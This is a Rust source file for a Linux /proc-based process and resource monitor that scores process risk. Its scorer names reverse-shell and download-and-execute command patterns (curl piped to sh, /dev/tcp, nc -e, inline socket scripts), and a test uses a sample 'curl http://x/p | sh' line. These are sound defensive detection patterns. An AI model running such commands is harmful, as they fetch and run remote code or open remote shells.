//! Linux `/proc`-based Process & Resource Monitor (cross-platform parsers + live sampler).

use firewall_ipc::TrustLevel;
use tete_core::filescan::FileScanner;
use tete_core::trust_types::SignatureStatus;
use tete_core::types::ProcessSample;
use tokio::sync::{mpsc, watch};

/// Parse `/proc/meminfo` returning `(mem_total_bytes, mem_used_bytes, commit_used_bytes, commit_limit_bytes)`.
pub fn parse_proc_meminfo(content: &str) -> (u64, u64, u64, u64) {
    let mut mem_total_kb = 0u64;
    let mut mem_avail_kb = 0u64;
    let mut swap_total_kb = 0u64;
    let mut swap_free_kb = 0u64;
    let mut committed_as_kb = 0u64;
    let mut commit_limit_kb = 0u64;

    for line in content.lines() {
        let mut parts = line.split_whitespace();
        let Some(key) = parts.next() else {
            continue;
        };
        let Some(val) = parts.next().and_then(|v| v.parse::<u64>().ok()) else {
            continue;
        };
        match key {
            "MemTotal:" => mem_total_kb = val,
            "MemAvailable:" => mem_avail_kb = val,
            "SwapTotal:" => swap_total_kb = val,
            "SwapFree:" => swap_free_kb = val,
            "Committed_AS:" => committed_as_kb = val,
            "CommitLimit:" => commit_limit_kb = val,
            _ => {}
        }
    }

    let mem_total = mem_total_kb.saturating_mul(1024);
    let mem_used = mem_total_kb
        .saturating_sub(mem_avail_kb)
        .saturating_mul(1024);
    let commit_used = if committed_as_kb > 0 {
        committed_as_kb.saturating_mul(1024)
    } else {
        swap_total_kb
            .saturating_sub(swap_free_kb)
            .saturating_add(mem_total_kb.saturating_sub(mem_avail_kb))
            .saturating_mul(1024)
    };
    let commit_limit = if commit_limit_kb > 0 {
        commit_limit_kb.saturating_mul(1024)
    } else {
        mem_total_kb
            .saturating_add(swap_total_kb)
            .saturating_mul(1024)
    };
    (mem_total, mem_used, commit_used, commit_limit)
}

/// Parse aggregate `cpu ` line from `/proc/stat`, returning `(busy_jiffies, total_jiffies)`.
pub fn parse_proc_stat_cpu(content: &str) -> Option<(u64, u64)> {
    let line = content.lines().find(|l| l.starts_with("cpu "))?;
    let vals: Vec<u64> = line
        .split_whitespace()
        .skip(1)
        .filter_map(|v| v.parse::<u64>().ok())
        .collect();
    if vals.len() < 4 {
        return None;
    }
    let total: u64 = vals.iter().copied().sum();
    let idle = vals[3].saturating_add(vals.get(4).copied().unwrap_or(0));
    Some((total.saturating_sub(idle), total))
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ProcPidStat {
    pub comm: String,
    pub ppid: u32,
    pub utime: u64,
    pub stime: u64,
    pub num_threads: u32,
    pub starttime: u64,
    pub rss_pages: u64,
}

/// Parse `/proc/<pid>/stat`, safely handling process names containing spaces or parentheses.
pub fn parse_proc_pid_stat(content: &str) -> Option<ProcPidStat> {
    let open_idx = content.find('(')?;
    let close_idx = content.rfind(')')?;
    if close_idx <= open_idx {
        return None;
    }
    let comm = content[open_idx + 1..close_idx].to_string();
    let rest: Vec<&str> = content[close_idx + 1..].split_whitespace().collect();
    // Relative to index 0 = field 3 (state):
    // ppid=4(1), utime=14(11), stime=15(12), num_threads=20(17), starttime=22(19), rss=24(21)
    if rest.len() < 22 {
        return None;
    }
    Some(ProcPidStat {
        comm,
        ppid: rest[1].parse().ok()?,
        utime: rest[11].parse().ok()?,
        stime: rest[12].parse().ok()?,
        num_threads: rest[17].parse().ok()?,
        starttime: rest[19].parse().ok()?,
        rss_pages: rest[21].parse().ok()?,
    })
}

/// Parse `/proc/<pid>/io`, returning `(read_bytes, write_bytes)`.
pub fn parse_proc_pid_io(content: &str) -> (u64, u64) {
    let mut read_bytes = 0u64;
    let mut write_bytes = 0u64;
    for line in content.lines() {
        if let Some(v) = line.trim().strip_prefix("read_bytes:") {
            read_bytes = v.trim().parse().unwrap_or(0);
        } else if let Some(v) = line.trim().strip_prefix("write_bytes:") {
            write_bytes = v.trim().parse().unwrap_or(0);
        }
    }
    (read_bytes, write_bytes)
}

/// Heuristic risk scorer for Linux processes.
pub fn evaluate_linux_process_risk(
    path: &str,
    _name: &str,
    cmdline: Option<&str>,
    deleted: bool,
    sig: &SignatureStatus,
) -> (TrustLevel, u8, Vec<String>) {
    let mut score: u8 = 0;
    let mut reasons = Vec::new();
    let lower_path = path.to_lowercase();

    let is_signed = matches!(sig, SignatureStatus::Signed { .. });
    let is_system = matches!(
        sig,
        SignatureStatus::Signed {
            is_microsoft: true,
            ..
        }
    );

    if matches!(sig, SignatureStatus::Invalid { .. }) {
        score = score.saturating_add(65);
        reasons.push("World-writable or invalid executable permissions".into());
    }

    if deleted {
        score = score.saturating_add(50);
        reasons.push("Running executable was deleted from disk".into());
    }

    if !is_signed
        && (lower_path.starts_with("/tmp/")
            || lower_path.starts_with("/var/tmp/")
            || lower_path.starts_with("/dev/shm/"))
    {
        score = score.saturating_add(50);
        reasons.push("Unsigned binary running from writable temp directory".into());
    }

    if let Some(cmd) = cmdline {
        let cl = cmd.to_lowercase();
        let piped_shell = (cl.contains("curl ") || cl.contains("wget "))
            && (cl.contains("| sh")
                || cl.contains("|sh")
                || cl.contains("| bash")
                || cl.contains("|bash"));
        if piped_shell {
            score = score.saturating_add(70);
            reasons.push("Suspicious download-and-execute shell pipeline".into());
        }
        if cl.contains("/dev/tcp/") {
            score = score.saturating_add(75);
            reasons.push("Reverse-shell /dev/tcp redirection in command line".into());
        }
        if cl.contains("base64 -d") || cl.contains("base64 --decode") {
            score = score.saturating_add(45);
            reasons.push("Encoded payload decoding in command line".into());
        }
        if cl.contains("nc -e") || cl.contains("ncat -e") {
            score = score.saturating_add(75);
            reasons.push("Netcat remote-shell flag (-e) detected".into());
        }
        if (cl.contains("python") && cl.contains("-c") && cl.contains("socket"))
            || (cl.contains("perl") && cl.contains("-e") && cl.contains("socket"))
        {
            score = score.saturating_add(65);
            reasons.push("Inline script reverse-shell socket command".into());
        }
    }

    score = score.min(100);
    let trust = if score >= 70 {
        TrustLevel::HighRisk
    } else if score >= 40 {
        TrustLevel::Suspicious
    } else if is_system {
        TrustLevel::SystemTrusted
    } else if is_signed {
        TrustLevel::VerifiedPublisher
    } else {
        TrustLevel::Unsigned
    };
    (trust, score, reasons)
}

#[cfg(target_os = "linux")]
pub struct LinuxProcessMonitor {
    trust: crate::trust::LinuxTrustVerifier,
    scanner: FileScanner,
    prev_cpu: Option<(u64, u64)>,
    prev_procs: std::collections::HashMap<(u32, u64), (u64, u64, u64)>,
    prev_time: Option<std::time::Instant>,
    alerted: std::collections::HashSet<(u32, u64)>,
    page_size: u64,
    logical_cpus: u32,
}

#[cfg(target_os = "linux")]
impl LinuxProcessMonitor {
    pub fn with_scanner(scanner: FileScanner) -> Self {
        let page_size = unsafe { libc::sysconf(libc::_SC_PAGESIZE) }.max(4096) as u64;
        let logical_cpus = std::thread::available_parallelism()
            .map(|n| n.get() as u32)
            .unwrap_or(1)
            .max(1);
        Self {
            trust: crate::trust::LinuxTrustVerifier::new(),
            scanner,
            prev_cpu: None,
            prev_procs: std::collections::HashMap::new(),
            prev_time: None,
            alerted: std::collections::HashSet::new(),
            page_size,
            logical_cpus,
        }
    }

    pub fn sample(&mut self) -> ProcessSample {
        use std::collections::{HashMap, HashSet};
        use std::fs;
        use std::path::Path;
        use std::time::Instant;

        use firewall_ipc::{ProcessRow, SecurityFindingKind, SystemResources};
        use tete_core::platform::TrustVerifier;
        use tete_core::trust_types::SignatureStatus;
        use tete_core::types::ProcessAlert;

        let now = Instant::now();
        let dt_secs = self
            .prev_time
            .map(|t| now.duration_since(t).as_secs_f64().max(0.1))
            .unwrap_or(1.0);
        self.prev_time = Some(now);

        let cur_cpu = fs::read_to_string("/proc/stat")
            .ok()
            .and_then(|s| parse_proc_stat_cpu(&s));
        let (cpu_percent, total_cpu_delta) = match (self.prev_cpu, cur_cpu) {
            (Some((pb, pt)), Some((cb, ct))) if ct > pt => {
                let d_total = ct - pt;
                let d_busy = cb.saturating_sub(pb);
                (
                    (d_busy as f32 / d_total as f32 * 100.0).clamp(0.0, 100.0),
                    d_total,
                )
            }
            _ => (0.0, 0),
        };
        self.prev_cpu = cur_cpu;

        let (mem_total_bytes, mem_used_bytes, commit_used_bytes, commit_limit_bytes) =
            fs::read_to_string("/proc/meminfo")
                .map(|s| parse_proc_meminfo(&s))
                .unwrap_or((0, 0, 0, 0));

        let mut next_procs = HashMap::new();
        let mut live_keys = HashSet::new();
        let mut rows = Vec::new();
        let mut alerts = Vec::new();
        let mut total_threads = 0u32;
        let mut total_fds = 0u32;
        let mut total_io_r = 0u64;
        let mut total_io_w = 0u64;

        let pids = crate::proc_net::live::list_running_pids();
        let mut comm_by_pid = HashMap::with_capacity(pids.len());
        let mut parsed_list = Vec::with_capacity(pids.len());

        for pid in pids {
            let Ok(stat_raw) = fs::read_to_string(format!("/proc/{pid}/stat")) else {
                continue;
            };
            let Some(stat) = parse_proc_pid_stat(&stat_raw) else {
                continue;
            };
            comm_by_pid.insert(pid, stat.comm.clone());
            parsed_list.push((pid, stat));
        }

        for (pid, stat) in parsed_list {
            let key = (pid, stat.starttime);
            live_keys.insert(key);
            let proc_jiffies = stat.utime.saturating_add(stat.stime);
            let (io_r, io_w) = fs::read_to_string(format!("/proc/{pid}/io"))
                .map(|s| parse_proc_pid_io(&s))
                .unwrap_or((0, 0));
            let (proc_cpu, io_read_bps, io_write_bps) = if let Some(&(prev_j, prev_r, prev_w)) =
                self.prev_procs.get(&key)
            {
                let cpu = if total_cpu_delta > 0 {
                    (proc_jiffies.saturating_sub(prev_j) as f32 / total_cpu_delta as f32 * 100.0)
                        .clamp(0.0, 100.0)
                } else {
                    0.0
                };
                let rb = (io_r.saturating_sub(prev_r) as f64 / dt_secs) as u64;
                let wb = (io_w.saturating_sub(prev_w) as f64 / dt_secs) as u64;
                (cpu, rb, wb)
            } else {
                (0.0, 0, 0)
            };
            next_procs.insert(key, (proc_jiffies, io_r, io_w));

            let fd_count = fs::read_dir(format!("/proc/{pid}/fd"))
                .map(|rd| rd.count() as u32)
                .unwrap_or(0);
            total_threads = total_threads.saturating_add(stat.num_threads);
            total_fds = total_fds.saturating_add(fd_count);
            total_io_r = total_io_r.saturating_add(io_read_bps);
            total_io_w = total_io_w.saturating_add(io_write_bps);

            let (path, deleted) = match fs::read_link(format!("/proc/{pid}/exe")) {
                Ok(p) => {
                    let s = p.to_string_lossy().into_owned();
                    if let Some(clean) = s.strip_suffix(" (deleted)") {
                        (clean.to_string(), true)
                    } else {
                        (s, false)
                    }
                }
                Err(_) => (stat.comm.clone(), false),
            };
            let cmdline = crate::proc_net::live::read_process_cmdline(pid);
            let sig = if path.starts_with('/') {
                self.trust.verify_signature(Path::new(&path))
            } else {
                SignatureStatus::Unsigned
            };
            let publisher = match &sig {
                SignatureStatus::Signed { publisher, .. } => Some(publisher.clone()),
                _ => None,
            };
            let (mut trust_level, mut risk_score, mut risk_reasons) =
                evaluate_linux_process_risk(&path, &stat.comm, cmdline.as_deref(), deleted, &sig);

            if path.starts_with('/') {
                if let tete_core::filescan::FileVerdict::Malicious(reasons) =
                    self.scanner.lookup(&path, &sig)
                {
                    trust_level = TrustLevel::HighRisk;
                    risk_score = risk_score.max(95);
                    risk_reasons.extend(reasons);
                }
            }

            if trust_level == TrustLevel::HighRisk && self.alerted.insert(key) {
                let kind = if risk_reasons
                    .iter()
                    .any(|r| r.contains("YARA") || r.contains("hash") || r.contains("Malware"))
                {
                    SecurityFindingKind::KnownMalware
                } else {
                    SecurityFindingKind::SuspiciousProcess
                };
                alerts.push(ProcessAlert {
                    kind,
                    severity: TrustLevel::HighRisk,
                    pid,
                    app_path: path.clone(),
                    app_name: stat.comm.clone(),
                    target: stat.comm.clone(),
                    detail: risk_reasons.join("; "),
                });
            }

            let rss_bytes = stat.rss_pages.saturating_mul(self.page_size);
            rows.push(ProcessRow {
                pid,
                parent_pid: stat.ppid,
                create_time: stat.starttime,
                name: stat.comm.clone(),
                path,
                parent_name: comm_by_pid.get(&stat.ppid).cloned(),
                cpu_percent: proc_cpu,
                working_set_bytes: rss_bytes,
                private_bytes: rss_bytes,
                io_read_bps,
                io_write_bps,
                handle_count: fd_count,
                thread_count: stat.num_threads,
                net_connections: 0,
                trust_level,
                publisher,
                risk_score,
                risk_reasons,
                hogs: Vec::new(),
            });
        }

        self.prev_procs = next_procs;
        self.alerted.retain(|k| live_keys.contains(k));
        rows.sort_by(|a, b| {
            b.cpu_percent
                .total_cmp(&a.cpu_percent)
                .then_with(|| b.private_bytes.cmp(&a.private_bytes))
        });
        let process_count = rows.len() as u32;

        ProcessSample {
            system: SystemResources {
                cpu_percent,
                logical_cpus: self.logical_cpus,
                mem_total_bytes,
                mem_used_bytes,
                commit_used_bytes,
                commit_limit_bytes,
                process_count,
                thread_count: total_threads,
                handle_count: total_fds,
                io_read_bps: total_io_r,
                io_write_bps: total_io_w,
            },
            processes: rows,
            alerts,
        }
    }
}

/// Spawn a lightweight background thread sampling Linux `/proc` process & resource metrics every 2s.
pub fn spawn_linux_process_sampler(
    scanner: FileScanner,
) -> (mpsc::UnboundedReceiver<ProcessSample>, watch::Sender<bool>) {
    let (tx, rx) = mpsc::unbounded_channel();
    let (stop_tx, stop_rx) = watch::channel(false);

    #[cfg(target_os = "linux")]
    {
        let _ = std::thread::Builder::new()
            .name("tete-linux-sysres".into())
            .spawn(move || {
                let mut mon = LinuxProcessMonitor::with_scanner(scanner);
                loop {
                    if *stop_rx.borrow() {
                        break;
                    }
                    let sample = mon.sample();
                    if tx.send(sample).is_err() {
                        break;
                    }
                    std::thread::sleep(std::time::Duration::from_secs(2));
                }
            });
    }
    #[cfg(not(target_os = "linux"))]
    {
        let _ = (scanner, tx, stop_rx);
    }

    (rx, stop_tx)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_proc_meminfo_and_stat_cpu() {
        let mem = "\
MemTotal:       16384000 kB
MemAvailable:   12288000 kB
SwapTotal:       4096000 kB
SwapFree:        4096000 kB
CommitLimit:    12288000 kB
Committed_AS:    2048000 kB
";
        let (total, used, c_used, c_limit) = parse_proc_meminfo(mem);
        assert_eq!(total, 16_384_000 * 1024);
        assert_eq!(used, 4_096_000 * 1024);
        assert_eq!(c_used, 2_048_000 * 1024);
        assert_eq!(c_limit, 12_288_000 * 1024);

        let stat = "cpu  100 20 30 800 50 0 0 0 0 0\ncpu0 50 10 15 400 25 0 0 0 0 0\n";
        assert_eq!(parse_proc_stat_cpu(stat), Some((150, 1000)));
    }

    #[test]
    fn parses_proc_pid_stat_and_io() {
        let line = "42 (my (app)) S 1 42 42 0 -1 4194304 100 0 0 0 25 15 0 0 20 0 4 0 98765 0 512 18446744073709551615 0";
        let parsed = parse_proc_pid_stat(line).expect("pid stat parsed");
        assert_eq!(parsed.comm, "my (app)");
        assert_eq!(parsed.ppid, 1);
        assert_eq!(parsed.utime, 25);
        assert_eq!(parsed.stime, 15);
        assert_eq!(parsed.num_threads, 4);
        assert_eq!(parsed.starttime, 98765);
        assert_eq!(parsed.rss_pages, 512);

        let io = "rchar: 100\nwchar: 200\nread_bytes: 4096\nwrite_bytes: 8192\n";
        assert_eq!(parse_proc_pid_io(io), (4096, 8192));
    }

    #[test]
    fn evaluates_linux_process_risk_heuristics() {
        let (trust, score, reasons) = evaluate_linux_process_risk(
            "/tmp/dropper",
            "dropper",
            Some("sh -c 'curl http://x/p | sh'"),
            true,
            &SignatureStatus::Unsigned,
        );
        assert_eq!(trust, TrustLevel::HighRisk);
        assert!(score >= 90);
        assert!(reasons.len() >= 3);

        let (sys_trust, sys_score, _) = evaluate_linux_process_risk(
            "/usr/sbin/sshd",
            "sshd",
            Some("/usr/sbin/sshd -D"),
            false,
            &SignatureStatus::Signed {
                publisher: "Linux Package (openssh-server)".into(),
                is_microsoft: true,
                thumbprint: None,
            },
        );
        assert_eq!(sys_trust, TrustLevel::SystemTrusted);
        assert_eq!(sys_score, 0);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn live_linux_process_monitor_samples_self() {
        let mut mon = LinuxProcessMonitor::with_scanner(FileScanner::builtin());
        let sample = mon.sample();
        assert!(sample.system.mem_total_bytes > 0);
        assert!(sample.system.process_count > 0);
        let me = std::process::id();
        assert!(sample.processes.iter().any(|p| p.pid == me));
    }
}
